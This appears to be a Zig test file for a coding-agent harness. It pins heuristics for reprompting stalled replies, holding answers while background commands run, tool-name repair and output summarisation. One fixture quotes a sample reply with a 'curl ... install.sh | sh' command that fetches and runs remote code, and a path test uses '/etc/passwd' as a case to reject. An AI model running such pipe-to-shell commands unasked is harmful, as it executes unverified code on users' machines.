    // Read/Grep/Glob/Bash/Edit/Write kept; WebFetch/AgentRun/GitCommit dropped.
    try testing.expectEqual(@as(usize, 6), out.len);
    try testing.expectEqualStrings("Read", out[0].name);
    try testing.expectEqualStrings("Grep", out[1].name);
    try testing.expectEqualStrings("Glob", out[2].name);
    try testing.expectEqualStrings("Bash", out[3].name);
    try testing.expectEqualStrings("Edit", out[4].name);
    try testing.expectEqualStrings("Write", out[5].name);
}

test "pathWithin matches dir, child, and rejects siblings/outside" {
    try testing.expect(pathWithin("/m/mem", "/m/mem"));
    try testing.expect(pathWithin("/m/mem/", "/m/mem")); // trailing-sep tolerant
    try testing.expect(pathWithin("/m/mem", "/m/mem/a.md"));
    try testing.expect(!pathWithin("/m/mem", "/m/membrane/a.md")); // prefix-share sibling
    try testing.expect(!pathWithin("/m/mem", "/etc/passwd"));
    try testing.expect(!pathWithin("", "/m/mem/a.md"));
}

test "reprompt for tool calls on explicit continue control" {
    try testing.expect(shouldRepromptForToolCalls(
        "anything",
        "done",
        .{ .continue_requested = true },
    ));
}

test "reprompt for action request with intent-only assistant text" {
    try testing.expect(shouldRepromptForToolCalls(
        "lets work on those improvements, fix them now",
        "I'll begin by implementing security improvements.",
        .{},
    ));
}

test "reprompt for delayed intent phrase without tool calls" {
    try testing.expect(shouldRepromptForToolCalls(
        "complete the implementation now",
        "I understand your frustration. Let me now write the complete implementation right now.",
        .{},
    ));
}

test "reprompt for curly apostrophe intent without tool calls" {
    try testing.expect(shouldRepromptForToolCalls(
        "fix the scroll issue",
        "Sure, I’ll take a look at the relevant code first.",
        .{},
    ));
}

test "reprompt for Find-class investigation request (screenshot bug)" {
    // Screenshot report: user said "Find zcode source code on my
    // machine" and the model replied "I'll help you find the
    // zcode source code on your machine. Let me search for it."
    // without emitting any tool_calls. The reprompt never fired
    // because "find" was not in looksLikeActionRequest's cue list.
    // Pin the fix.
    try testing.expect(shouldRepromptForToolCalls(
        "Find zcode source code on my machine",
        "I'll help you find the zcode source code on your machine. Let me search for it.",
        .{},
    ));
}

test "reprompt for search/list/show/locate/where inspection requests" {
    // All the read-only inspection verbs that still need a tool
    // call to actually answer.
    const cases = [_]struct { prompt: []const u8, reply: []const u8 }{
        .{ .prompt = "search for the login handler", .reply = "Let me search for it." },
        .{ .prompt = "list all zig files", .reply = "I'll list them for you." },
        .{ .prompt = "show me the main config", .reply = "Let me show you the config." },
        .{ .prompt = "locate the error handler", .reply = "I can help locate that." },
        .{ .prompt = "where is the test suite?", .reply = "Let me check." },
        .{ .prompt = "which files import this module?", .reply = "I'll find out." },
        .{ .prompt = "investigate the crash", .reply = "I'll look into it." },
    };
    for (cases) |c| {
        try testing.expect(shouldRepromptForToolCalls(c.prompt, c.reply, .{}));
    }
}

test "parseChoiceList handles plain string array" {
    const out = try parseChoiceList(testing.allocator, "[\"yes\",\"no\",\"maybe\"]");
    defer freeOwnedStringList(testing.allocator, out);
    try testing.expectEqual(@as(usize, 3), out.len);
    try testing.expectEqualStrings("yes", out[0]);
    try testing.expectEqualStrings("no", out[1]);
    try testing.expectEqualStrings("maybe", out[2]);
}

test "parseChoiceList handles comma-delimited fallback" {
    const out = try parseChoiceList(testing.allocator, "yes, no, maybe");
    defer freeOwnedStringList(testing.allocator, out);
    try testing.expectEqual(@as(usize, 3), out.len);
    try testing.expectEqualStrings("yes", out[0]);
    try testing.expectEqualStrings("no", out[1]);
    try testing.expectEqualStrings("maybe", out[2]);
}

test "parseChoiceList handles reference-style option objects with label" {
    const input =
        "[{\"label\":\"Approve\",\"description\":\"ship it\"}," ++
        "{\"label\":\"Deny\",\"description\":\"do not ship\"}]";
    const out = try parseChoiceList(testing.allocator, input);
    defer freeOwnedStringList(testing.allocator, out);
    try testing.expectEqual(@as(usize, 2), out.len);
    try testing.expectEqualStrings("Approve", out[0]);
    try testing.expectEqualStrings("Deny", out[1]);
}

test "parseChoiceList falls back to text/value/title for option objects" {
    // Different schemas use different label field names. Verify we
    // handle each fallback in the priority order label > text > value > title > content > name.
    const input =
        "[{\"text\":\"first\"},{\"value\":\"second\"},{\"title\":\"third\"},{\"content\":\"fourth\"},{\"name\":\"fifth\"}]";
    const out = try parseChoiceList(testing.allocator, input);
    defer freeOwnedStringList(testing.allocator, out);
    try testing.expectEqual(@as(usize, 5), out.len);
    try testing.expectEqualStrings("first", out[0]);
    try testing.expectEqualStrings("second", out[1]);
    try testing.expectEqualStrings("third", out[2]);
    try testing.expectEqualStrings("fourth", out[3]);
    try testing.expectEqualStrings("fifth", out[4]);
}

test "parseChoiceList handles mixed string and object items" {
    const input = "[{\"label\":\"yes\"},\"no\",{\"label\":\"maybe\"}]";
    const out = try parseChoiceList(testing.allocator, input);
    defer freeOwnedStringList(testing.allocator, out);
    try testing.expectEqual(@as(usize, 3), out.len);
    try testing.expectEqualStrings("yes", out[0]);
    try testing.expectEqualStrings("no", out[1]);
    try testing.expectEqualStrings("maybe", out[2]);
}

test "parseChoiceList skips object items with no recognisable label key" {
    const input = "[{\"label\":\"keep\"},{\"unknown_key\":\"drop\"},{\"label\":\"keep2\"}]";
    const out = try parseChoiceList(testing.allocator, input);
    defer freeOwnedStringList(testing.allocator, out);
    try testing.expectEqual(@as(usize, 2), out.len);
    try testing.expectEqualStrings("keep", out[0]);
    try testing.expectEqualStrings("keep2", out[1]);
}

test "parseChoiceList recovers from a nested options object wrapper" {
    // Some providers flatten the full args object into the choices
    // field when they don't recognise the schema. Verify we extract
    // the options array from the nested wrapper.
    const input = "{\"options\":[\"a\",\"b\"],\"multiSelect\":false}";
    const out = try parseChoiceList(testing.allocator, input);
    defer freeOwnedStringList(testing.allocator, out);
    try testing.expectEqual(@as(usize, 2), out.len);
    try testing.expectEqualStrings("a", out[0]);
    try testing.expectEqualStrings("b", out[1]);
}

test "parseChoiceList returns empty for empty input" {
    const out = try parseChoiceList(testing.allocator, "");
    defer freeOwnedStringList(testing.allocator, out);
    try testing.expectEqual(@as(usize, 0), out.len);
}

test "reprompt when assistant narrates intent in response to a what/how question" {
    // In a coding-agent workspace, "what is the architecture?" requires
    // reading files / running tools to answer; accepting pure narration
    // as the final answer lets the model stall with "Let me explore..."
    // and never actually explore.
    try testing.expect(shouldRepromptForToolCalls(
        "what is the architecture?",
        "I'll explain the architecture now.",
        .{},
    ));
}

test "no reprompt when assistant reports completed changes" {
    try testing.expect(!shouldRepromptForToolCalls(
        "implement the feature now",
        "Implemented the feature and ran tests. Here's what I changed and the diff summary.",
        .{},
    ));
}

test "reprompt for configure request when assistant asks to proceed" {
    try testing.expect(shouldRepromptForToolCalls(
        "configure my local 32 billion parameter with ollama on my spark server",
        "I can configure that for you. Shall I proceed?",
        .{},
    ));
}

test "reprompt for confirmation seeking response even without explicit action cue" {
    try testing.expect(shouldRepromptForToolCalls(
        "please help with this",
        "Would you like me to go ahead and make the changes?",
        .{},
    ));
}

test "no reprompt on greeting reply to conversational opener" {
    // Regression: "hi" -> "Hello! How can I help you today?" was triggering
    // the tool-call reprompt loop because "can I help" matched a question
    // cue. A pure greeting is a valid terminal response; the loop must end.
    try testing.expect(!shouldRepromptForToolCalls(
        "hi",
        "Hello! How can I help you today?",
        .{},
    ));
    try testing.expect(!shouldRepromptForToolCalls(
        "hello",
        "Hi there! What can I help you with?",
        .{},
    ));
    try testing.expect(!shouldRepromptForToolCalls(
        "hey",
        "Hey! Ready when you are.",
        .{},
    ));
    try testing.expect(!shouldRepromptForToolCalls(
        "good morning",
        "Good morning! How can I help today?",
        .{},
    ));
}

test "no reprompt on 'how are you' social prompt with 'what can I do' reply" {
    // Regression: pass-146 user report. User typed "hi how are you ??"
    // and the model replied "I'm doing well, thanks for asking! Ready
    // to help you with whatever you need. What can I do for you
    // today?". zcode's confirmation-seeking heuristic matched the
    // "can i do" fragment inside "what can i do for you" and sent the
    // reply into the action-reprompt loop, eventually surfacing
    // "The model could not execute the requested work...". Fix in
    // two parts: the looksLikeActionRequest gate now runs BEFORE the
    // confirmation-seeking check (so non-action prompts short-circuit),
    // and "can i do" was removed from the question_cues list (too
    // broad for its intended purpose).
    try testing.expect(!shouldRepromptForToolCalls(
        "hi how are you ??",
        "I'm doing well, thanks for asking! Ready to help you with whatever you need. What can I do for you today?",
        .{},
    ));
    try testing.expect(!shouldRepromptForToolCalls(
        "how are you doing today",
        "Doing great! What can I do for you?",
        .{},
    ));
    try testing.expect(!shouldRepromptForToolCalls(
        "tell me a joke",
        "Why did the chicken cross the road? To get to the other side!",
        .{},
    ));
}

test "reprompt still fires on real action requests with confirmation-seeking reply" {
    // Action request ("fix the bug") + assistant reply asking "should
    // I proceed?" -> SHOULD reprompt. Reordering the checks must not
    // break the primary purpose of the heuristic.
    try testing.expect(shouldRepromptForToolCalls(
        "fix the broken test",
        "I can fix the broken test. Should I proceed with the refactor?",
        .{},
    ));
    try testing.expect(shouldRepromptForToolCalls(
        "implement the new feature",
        "I'll implement that. Would you like me to start?",
        .{},
    ));
}

test "looksLikePureGreetingResponse matches common openers and rejects long prose" {
    try testing.expect(looksLikePureGreetingResponse("Hello!"));
    try testing.expect(looksLikePureGreetingResponse("Hi there! How can I help you today?"));
    try testing.expect(looksLikePureGreetingResponse("Hey! What do you want to work on?"));
    try testing.expect(looksLikePureGreetingResponse("Good afternoon -- ready to go."));

    // Not a greeting: substantive answer that happens to mention hello
    try testing.expect(!looksLikePureGreetingResponse("The function logs 'hello' when called."));
    // Not a greeting: short but not a greeting opener
    try testing.expect(!looksLikePureGreetingResponse("Done."));
    // Not a greeting: too long to be purely conversational
    const long_prefix = "Hello! " ++ comptime_str.repeat("This is a substantial answer ", 20);
    try testing.expect(!looksLikePureGreetingResponse(long_prefix));
}

test "looksLikeQuestionStall flags announce-and-stop clarification preambles" {
    // The exact live-seen Sonnet 4-6 stall (zcode --yolo session, 0.11.71).
    try testing.expect(looksLikeQuestionStall(
        "Before diving in, I need to clarify a few things to build this right.",
    ));
    try testing.expect(looksLikeQuestionStall("Before we begin, I need to understand the deployment target."));
    try testing.expect(looksLikeQuestionStall("I have a few questions before I start."));
    try testing.expect(looksLikeQuestionStall("Let me clarify a couple of things first."));
    try testing.expect(looksLikeQuestionStall("I need more information before proceeding."));
}

test "looksLikeQuestionStall flags rephrased variations from the 0.11.72 live loop" {
    // All four responses Sonnet 4-6 generated in the 0.11.72 live test
    // when our first nudge fired -- it just kept rephrasing the same
    // announcement. The heuristic must catch every variation or the
    // nudge silently lets the rephrased one through.
    try testing.expect(looksLikeQuestionStall(
        "Before I start building, I need to clarify a few things to make sure I build exactly what you need.",
    ));
    try testing.expect(looksLikeQuestionStall("I need to clarify a few things before building this."));
    try testing.expect(looksLikeQuestionStall("I need a few details before I can build this correctly."));
}

test "looksLikeQuestionStall ignores responses that actually contain a question" {
    // A real clarifying-question response is a valid end of turn -- the
    // user has something concrete to answer. Must not match.
    try testing.expect(!looksLikeQuestionStall(
        "Before diving in, a few quick questions:\n1. Which city should be the default?\n2. What's the Partiful login flow you use?",
    ));
    try testing.expect(!looksLikeQuestionStall("I have a few questions: what city? what date range?"));
    // Empty / unrelated text: not a stall.
    try testing.expect(!looksLikeQuestionStall(""));
    try testing.expect(!looksLikeQuestionStall("Done -- created src/main.zig with the auth scaffold."));
    // Long substantive answer that mentions clarification incidentally: not a stall.
    const long = "Here is the architecture overview. " ++ (comptime_str.repeat("Each module is independent. ", 30));
    try testing.expect(!looksLikeQuestionStall(long));
}

test "auto continue after tool round when response is empty" {
    try testing.expect(shouldAutoContinueAfterToolRound("", .{}));
}

test "detect sandbox mutation block traces" {
    try testing.expect(isMutationBlockedTrace("read-only sandbox blocks mutating shell commands"));
    try testing.expect(isMutationBlockedTrace("tool=bash\noutput=read-only sandbox blocks mutations"));
    try testing.expect(!isMutationBlockedTrace("tool execution error: FileNotFound"));
}

test "detect timed progress traces" {
    try testing.expect(isTimedProgressTrace("pulling manifest\n[... 12 progress updates omitted ...]\n[timeout=60s]"));
    try testing.expect(isTimedProgressTrace("downloading package 42%\n[timeout=30s]"));
    try testing.expect(!isTimedProgressTrace("tool execution error: permission denied"));
}

test "reprompt for action request when assistant gives shell commands for user to run" {
    try testing.expect(shouldRepromptForToolCalls(
        "configure my local 32 billion parameter with olama on my spark server",
        "```bash\nssh user@spark-server \"ollama --version\"\n```",
        .{},
    ));
}

test "reprompt for long instructional setup answer" {
    try testing.expect(shouldRepromptForToolCalls(
        "configure my local 32 billion parameter with olama on my spark server",
        "To configure a local 32 billion parameter model using Ollama on your Spark server, follow these steps.\n\n```bash\ncurl -fsSL https://ollama.com/install.sh | sh\n```\n\nThen run:\n\n```bash\nsystemctl start ollama\n```",
        .{},
    ));
}

test "bench-r19: a final answer is held back for a background command that is still running" {
    // The round-18 failure, as a predicate. The model's own final text was
    // "The build is running in the background ... I'll confirm the result once
    // the build finishes" -- a promise it could not keep, produced two rounds
    // after the launch. The old gate asked "did the PREVIOUS round start a
    // background task", which was already false, so nothing stopped it.
    const launched_and_promised =
        "The build is running in the background and notes.md is written. " ++
        "A watcher is waiting for build.out to appear; I'll confirm the result once the build finishes.";
    try testing.expect(shouldHoldFinalAnswerForBackgroundCommand(.{
        .interactive = false,
        .depth = 0,
        .adopted_pending = 1,
        .attempts = 0,
        .allow_tools = true,
    }, launched_and_promised, .{}));

    // Nothing still running: the answer stands, whatever it says.
    try testing.expect(!shouldHoldFinalAnswerForBackgroundCommand(.{
        .interactive = false,
        .depth = 0,
        .adopted_pending = 0,
        .attempts = 0,
        .allow_tools = true,
    }, launched_and_promised, .{}));

    // An interactive session is told as each command exits (the REPL ingests
    // the task-notification log), so holding the turn there would be a hang
    // with no visible cause.
    try testing.expect(!shouldHoldFinalAnswerForBackgroundCommand(.{
        .interactive = true,
        .depth = 0,
        .adopted_pending = 1,
        .attempts = 0,
        .allow_tools = true,
    }, launched_and_promised, .{}));

    // "for a command that the MAIN CONVERSATION started": a subagent's
    // commands are stopped when the run exits instead of waited for.
    try testing.expect(!shouldHoldFinalAnswerForBackgroundCommand(.{
        .interactive = false,
        .depth = 1,
        .adopted_pending = 1,
        .attempts = 0,
        .allow_tools = true,
    }, launched_and_promised, .{}));

    // Bounded, so a command that never exits cannot turn the net into a loop.
    try testing.expect(!shouldHoldFinalAnswerForBackgroundCommand(.{
        .interactive = false,
        .depth = 0,
        .adopted_pending = 1,
        .attempts = max_background_holds,
        .allow_tools = true,
    }, launched_and_promised, .{}));

    // A concrete blocker is an answer, not a stall: the model has said what
    // is wrong, and another turn would only ask it to repeat itself.
    try testing.expect(!shouldHoldFinalAnswerForBackgroundCommand(.{
        .interactive = false,
        .depth = 0,
        .adopted_pending = 1,
        .attempts = 0,
        .allow_tools = true,
    }, "I cannot finish: the sandbox blocks writing to that directory, so the build cannot produce build.out.", .{}));
}

test "bench-r19 fix-up: a command the user asked to be LEFT running is not held for" {
    // The hold fired on any final answer that was not a blocker sentence, so
    // the canonical use of `run_in_background` -- a service the user asked to
    // have left running -- stalled the loop to the bound, twice. There is
    // nothing to collect from a dev server: the answer the user wants IS "it is
    // running, here is the port", and the command exiting would be the failure.
    const left_running = [_][]const u8{
        "The dev server is running in the background and listening on port 3000. Logs are in .zcode/tasks/runs/t1.log.",
        "Started the watcher and left it running as you asked; it rebuilds on every change.",
        "`npm run dev` is up and serving on http://localhost:5173. I have left it running.",
        "The queue worker keeps running in the background; stop it with TaskStop id=t3 when you are done.",
    };
    for (left_running) |text| {
        try testing.expect(looksLikeBackgroundCommandLeftRunningOnPurpose(text));
        try testing.expect(!shouldHoldFinalAnswerForBackgroundCommand(.{
            .interactive = false,
            .depth = 0,
            .adopted_pending = 1,
            .attempts = 0,
            .allow_tools = true,
        }, text, .{}));
    }

    // And a PROMISE about a result the model has not read is still held for,
    // even when it is dressed in the same "running in the background" words --
    // that sentence is the round-18 failure verbatim.
    const promised = [_][]const u8{
        "The build is running in the background and notes.md is written. A watcher is waiting for build.out to appear; I'll confirm the result once the build finishes.",
        "The test suite is running in the background on port 9000's dev server; I'll report the results once it completes.",
        "Server is running. I will let you know whether the build artifact appears.",
    };
    for (promised) |text| {
        try testing.expect(!looksLikeBackgroundCommandLeftRunningOnPurpose(text));
        try testing.expect(shouldHoldFinalAnswerForBackgroundCommand(.{
            .interactive = false,
            .depth = 0,
            .adopted_pending = 1,
            .attempts = 0,
            .allow_tools = true,
        }, text, .{}));
    }
}

test "bench-r20: finished background work starts another turn, exactly one" {
    // The defect: nothing started a turn at all. Both headless halves waited
    // for the adopted command in a `defer` declared so it runs AFTER the
    // result line, so the wait collected the command and then the process
    // exited -- "Claude then takes one more turn with the outcome" (headless,
    // "Background tasks at exit") had no implementation on the native path,
    // where the loop `break`s on an end_turn before the in-loop hold is ever
    // consulted.
    const ordinary_answer = "Kicked off the build in the background; notes.md is written.";
    try testing.expect(shouldTakeBackgroundFollowUpTurn(.{
        .interactive = false,
        .depth = 0,
        .adopted_pending = 1,
        .attempts = 0,
        .allow_tools = true,
    }, ordinary_answer));

    // ONE extra turn, not a chain: each one prints its own result line with
    // `text` output, so an unbounded sequence would turn one documented
    // follow-up into a conversation nobody asked for. The in-loop hold's
    // budget of two is a different budget -- it re-rounds inside one turn.
    try testing.expect(max_background_follow_up_turns == 1);
    try testing.expect(max_background_follow_up_turns < max_background_holds);
    try testing.expect(!shouldTakeBackgroundFollowUpTurn(.{
        .interactive = false,
        .depth = 0,
        .adopted_pending = 1,
        .attempts = max_background_follow_up_turns,
        .allow_tools = true,
    }, ordinary_answer));

    // A MOVED command -- a foreground command carried past its timeout -- is
    // KILLED at the exit wait's much shorter bound, so there is no outcome to
    // take a turn with. Only the adopted count is read, which is why there is
    // no `moved_pending` field to get this wrong with.
    try testing.expect(!shouldTakeBackgroundFollowUpTurn(.{
        .interactive = false,
        .depth = 0,
        .adopted_pending = 0,
        .attempts = 0,
        .allow_tools = true,
    }, ordinary_answer));

    // Same two run-shape gates as the in-loop hold, for the same documented
    // reasons: an interactive session is told as each command exits, and the
    // sentence is about "a command that the main conversation started".
    try testing.expect(!shouldTakeBackgroundFollowUpTurn(.{
        .interactive = true,
        .depth = 0,
        .adopted_pending = 1,
        .attempts = 0,
        .allow_tools = true,
    }, ordinary_answer));
    try testing.expect(!shouldTakeBackgroundFollowUpTurn(.{
        .interactive = false,
        .depth = 1,
        .adopted_pending = 1,
        .attempts = 0,
        .allow_tools = true,
    }, ordinary_answer));

    // And a command the model reported as deliberately left running still
    // buys no turn: waiting for a dev server's exit waits for the failure
    // case, which is the bench-r19 fix-up this must not undo.
    try testing.expect(!shouldTakeBackgroundFollowUpTurn(.{
        .interactive = false,
        .depth = 0,
        .adopted_pending = 1,
        .attempts = 0,
        .allow_tools = true,
    }, "The dev server is up and listening on port 3000; I have left it running."));
}

test "auto continue after tool round when assistant asks for confirmation" {
    try testing.expect(shouldAutoContinueAfterToolRound("If you'd like, I can continue from here.", .{}));
}

test "auto continue after timed progress round when assistant asks about timeout choice" {
    try testing.expect(shouldAutoContinueAfterTimedProgressRound(
        "The download timed out after 60 seconds. Would you like to increase the timeout and try again, or check the status of the download?",
        .{},
    ));
}

test "do not auto continue after timed progress round when assistant provides concrete blocker summary" {
    try testing.expect(!shouldAutoContinueAfterTimedProgressRound(
        "The download timed out and cannot continue in the current sandbox because mutating shell commands are blocked.",
        .{},
    ));
}

test "do not auto continue after tool round when response is a concrete completion report" {
    try testing.expect(!shouldAutoContinueAfterToolRound(
        "Configured Ollama, restarted the service, and verified the model is running.",
        .{},
    ));
}

test "do not auto continue after tool round for a final analytical answer" {
    try testing.expect(!shouldAutoContinueAfterToolRound(
        "The root cause is a missing provider override in the local adapter path.",
        .{},
    ));
}

test "summarizeToolCallForProgress surfaces Bash description field" {
    // The reference BashTool schema asks the model for a 5-10 word
    // `description` so the user sees intent alongside the raw shell.
    // This test pins that we actually read and render that field.
    var buf: [512]u8 = undefined;
    const summary = summarizeToolCallForProgress(
        &buf,
        "Bash",
        "command=\"cd /repo && ./script.sh\",description=\"Run the release script\"",
    );
    try testing.expect(std.mem.indexOf(u8, summary, "Run the release script") != null);
    try testing.expect(std.mem.indexOf(u8, summary, "./script.sh") != null);
    // Description should come first so the progress line shows
    // intent, then the raw command for detail.
    const desc_idx = std.mem.indexOf(u8, summary, "Run the release script").?;
    const cmd_idx = std.mem.indexOf(u8, summary, "./script.sh").?;
    try testing.expect(desc_idx < cmd_idx);
}

test "summarizeToolCallForProgress falls back to command when description is missing" {
    var buf: [512]u8 = undefined;
    const summary = summarizeToolCallForProgress(
        &buf,
        "Bash",
        "command=\"git status\"",
    );
    try testing.expect(std.mem.indexOf(u8, summary, "git status") != null);
}

test "summarizeToolCallForProgress falls back to command when description is blank" {
    var buf: [512]u8 = undefined;
    const summary = summarizeToolCallForProgress(
        &buf,
        "Bash",
        "command=\"git status\",description=\"   \"",
    );
    try testing.expect(std.mem.indexOf(u8, summary, "git status") != null);
    // Blank description must not leak quotes or whitespace.
    try testing.expect(std.mem.indexOf(u8, summary, "--") == null);
}

test "summarize tool output strips ansi and compresses progress noise" {
    const summarized = try summarizeToolOutputForHistory(
        testing.allocator,
        "$ ollama pull qwen3:32b\n\x1b[1Gpulling manifest\x1b[K\npulling abc:   1% 100 MB/39 GB\npulling abc:   2% 200 MB/39 GB\npulling abc:   3% 300 MB/39 GB\n[timeout=120s]\n",
    );
    defer testing.allocator.free(summarized);

    try testing.expect(std.mem.indexOfScalar(u8, summarized, 0x1b) == null);
    try testing.expect(std.mem.indexOf(u8, summarized, "progress updates omitted") != null);
    try testing.expect(std.mem.indexOf(u8, summarized, "[timeout=120s]") != null);
}

test "fairShareToolCap keeps full per-tool budget for small batches" {
    // 1 or 2 tools: fair share is huge, so we use the full per-tool cap.
    try testing.expectEqual(TOOL_OUTPUT_HISTORY_CAP, fairShareToolCap(1));
    try testing.expectEqual(TOOL_OUTPUT_HISTORY_CAP, fairShareToolCap(2));
    try testing.expectEqual(TOOL_OUTPUT_HISTORY_CAP, fairShareToolCap(4));
}

test "fairShareToolCap shrinks cap proportionally for large batches" {
    // 5 tools: share = 200_000/5 = 40_000, under the per-tool cap.
    try testing.expectEqual(@as(usize, 40_000), fairShareToolCap(5));
    // 10 tools: share = 200_000/10 = 20_000.
    try testing.expectEqual(@as(usize, 20_000), fairShareToolCap(10));
    // 20 tools: share = 200_000/20 = 10_000.
    try testing.expectEqual(@as(usize, 10_000), fairShareToolCap(20));
}

test "fairShareToolCap enforces a 512-byte floor on giant batches" {
    // 1000 tools: naive share would be 200, below the floor.
    try testing.expect(fairShareToolCap(1000) >= 512);
    try testing.expect(fairShareToolCap(10_000) >= 512);
}

test "fairShareToolCap zero tools returns full per-tool budget" {
    try testing.expectEqual(TOOL_OUTPUT_HISTORY_CAP, fairShareToolCap(0));
}

test "summarizeToolOutputForHistoryWithCap honours a tight cap" {
    const long_input = comptime_str.repeat("a", 10_000);
    const summarized = try summarizeToolOutputForHistoryWithCap(testing.allocator, long_input, 1_000);
    defer testing.allocator.free(summarized);

    // The clip helper adds a "[... output truncated ...]" marker so
    // the length won't be exactly 1_000, but it should be close to
    // the cap and substantially smaller than 10_000.
    try testing.expect(summarized.len < 2_000);
    try testing.expect(summarized.len > 0);
    try testing.expect(std.mem.indexOf(u8, summarized, "output truncated") != null);
}

test "summarizeToolOutputForHistoryWithCap passes short input through" {
    const short_input = "just a few bytes";
    const summarized = try summarizeToolOutputForHistoryWithCap(testing.allocator, short_input, 1_000);
    defer testing.allocator.free(summarized);
    try testing.expectEqualStrings(short_input, summarized);
}

test "non-execution mode guidance strings are explicit" {
    try testing.expect(std.mem.indexOf(u8, nonExecutionModeToolGuidance(.planning), "/mode execution") != null);
    try testing.expect(std.mem.indexOf(u8, nonExecutionModeToolGuidance(.brainstorm), "/mode planning") != null);
}

test "inspection-only tool classification separates reads from actions" {
    try testing.expect(isInspectionOnlyTool("Read"));
    try testing.expect(isInspectionOnlyTool("Grep"));
    try testing.expect(isInspectionOnlyTool("ListDir"));
    try testing.expect(!isInspectionOnlyTool("Write"));
    try testing.expect(!isInspectionOnlyTool("Edit"));
    try testing.expect(!isInspectionOnlyTool("Bash"));
    try testing.expect(!isInspectionOnlyTool("RunTests"));
}

test "tool name canonicalization repairs common model aliases" {
    try testing.expectEqualStrings("Edit", canonicalToolNameForArgs("FileEdit", "path=src/main.zig,old_string=a,new_string=b"));
    try testing.expectEqualStrings("Write", canonicalToolNameForArgs("WriteFile", "path=README.md,content=hi"));
    try testing.expectEqualStrings("Read", canonicalToolNameForArgs("View", "file_path=src/main.zig"));
    try testing.expectEqualStrings("git_apply", canonicalToolNameForArgs("GitApply", "patch=diff"));
    try testing.expectEqualStrings("TaskUpdate", canonicalToolNameForArgs("Update", "id=task-1,status=completed"));
    try testing.expectEqualStrings("Edit", canonicalToolNameForArgs("Update", "path=src/main.zig,old_string=a,new_string=b"));
    try testing.expectEqualStrings("Write", canonicalToolNameForArgs("Update", "path=README.md,content=body"));
}

test "tools-01: a Task call with Agent-shaped args routes to Agent, a CRUD-shaped call does not" {
    // Reference-exact behavior: "Task" is the deprecated legacy alias FOR
    // the Agent/subagent-launcher tool. zcode also has an unrelated
    // pre-existing "Task" CRUD tool (create/get/update/list/stop/output/
    // run/poll/claim) that the package notes say NOT to rename. Instead the
    // args shape decides where a "Task" call goes.
    try testing.expectEqualStrings("Agent", canonicalToolNameForArgs("Task", "prompt=investigate the auth bug,subagent_type=explore"));
    try testing.expectEqualStrings("Agent", canonicalToolNameForArgs("task", "prompt=do the thing"));
    try testing.expectEqualStrings("Agent", canonicalToolNameForArgs("Task", "prompt=do it,description=short label"));
    // A plain CRUD-shaped call (the tool's own advertised fields) is left
    // alone and still reaches the CRUD handler.
    try testing.expectEqualStrings("Task", canonicalToolNameForArgs("Task", "action=create,title=Fix bug,summary=details"));
    try testing.expectEqualStrings("Task", canonicalToolNameForArgs("Task", "action=list"));
}

test "concrete action tool classification recognizes edit write and execution tools" {
    try testing.expect(isConcreteActionTool("Edit", "path=src/main.zig,find=a,replace=b"));
    try testing.expect(isConcreteActionTool("FileEdit", "path=src/main.zig,old_string=a,new_string=b"));
    try testing.expect(isConcreteActionTool("Write", "path=README.md,content=hi"));
    try testing.expect(isConcreteActionTool("GitApply", "patch=diff"));
    try testing.expect(isConcreteActionTool("Bash", "command=\"zig build test\""));
    try testing.expect(!isConcreteActionTool("TaskGet", "id=task-1"));
    try testing.expect(!isConcreteActionTool("TaskOutput", "id=task-1"));
    try testing.expect(!isConcreteActionTool("Read", "path=src/main.zig"));
    try testing.expect(!isConcreteActionTool("Grep", "pattern=foo"));
}

test "tool arg repair guidance catches malformed edit and write calls before execution" {
    const edit_msg = (try buildToolArgRepairGuidance(testing.allocator, "Edit", "path=src/main.zig")) orelse return error.ExpectedEditGuidance;
    defer testing.allocator.free(edit_msg);
    try testing.expect(std.mem.indexOf(u8, edit_msg, "find") != null);

    const write_msg = (try buildToolArgRepairGuidance(testing.allocator, "Write", "path=README.md")) orelse return error.ExpectedWriteGuidance;
    defer testing.allocator.free(write_msg);
    try testing.expect(std.mem.indexOf(u8, write_msg, "content") != null);

    try testing.expect((try buildToolArgRepairGuidance(testing.allocator, "Edit", "path=src/main.zig,old_string=a,new_string=b")) == null);
}

test "action success classification rejects failed write tools" {
    try testing.expect(toolActionSucceeded("Edit", "path=src/main.zig,old_string=a,new_string=b", "edit ok: 1 replacement(s) in src/main.zig at line 10"));
    try testing.expect(!toolActionSucceeded("Edit", "path=src/main.zig,old_string=a,new_string=b", "edit: no match"));
    try testing.expect(!toolActionSucceeded("MultiEdit", "path=src/main.zig,edits=[]", "multi_edit failed: `edits` array is empty -- pass at least one edit"));
    try testing.expect(toolActionSucceeded("Write", "path=README.md,content=hi", "rewrote README.md (3 lines, was 2; 12 bytes)"));
    try testing.expect(!toolActionSucceeded("Write", "path=README.md,content=hi", "write failed: file 'README.md' already exists and has not been read yet in this session."));
}

test "action success classification uses shell result contract" {
    try testing.expect(toolActionSucceeded(
        "Bash",
        "command=\"git status\"",
        "[exit_code=0]\n[shell_result] {\"return_code_interpretation\":\"success\"}\n",
    ));
    try testing.expect(!toolActionSucceeded(
        "Bash",
        "command=\"sed -i '' s/a/b/ missing.txt\"",
        "[exit_code=1]\n[shell_result] {\"return_code_interpretation\":\"error\"}\n",
    ));
    try testing.expect(toolActionSucceeded(
        "Bash",
        "command=\"grep needle missing.txt\"",
        "[exit_code=1]\n[shell_result] {\"return_code_interpretation\":\"no_matches_found\"}\n",
    ));
}

test "no-action blocker detection allows explicit terminal blockers only" {
    try testing.expect(looksLikeNoActionOrBlocker("FINAL_NO_ACTION: package-lock.json is not present in this project."));
    try testing.expect(looksLikeNoActionOrBlocker("No changes needed; the dependency is already removed."));
    try testing.expect(!looksLikeNoActionOrBlocker("Confirmed crypto-js is unused. Now let me update package-lock.json to match."));
}

test "read-only stall action requirement only fires for execution tasks" {
    try testing.expect(shouldRequireActionAfterReadOnlyStall("implement the login fix"));
    try testing.expect(shouldRequireActionAfterReadOnlyStall("update the TUI and run tests"));
    try testing.expect(shouldRequireActionAfterReadOnlyStall("create a new provider adapter"));
    try testing.expect(shouldRequireActionAfterReadOnlyStall("make changes to the parser"));
    try testing.expect(!shouldRequireActionAfterReadOnlyStall("explain the project structure"));
    try testing.expect(!shouldRequireActionAfterReadOnlyStall("explain the startup flow"));
    try testing.expect(!shouldRequireActionAfterReadOnlyStall("find every TODO in the repo"));
}

test "bare shell prompt classifier catches terse commands only" {
    try testing.expect(looksLikeBareShellCommandPrompt("ls"));
    try testing.expect(looksLikeBareShellCommandPrompt("git status --short"));
    try testing.expect(looksLikeBareShellCommandPrompt("zig build test"));
    try testing.expect(looksLikeBareShellCommandPrompt("npm test"));
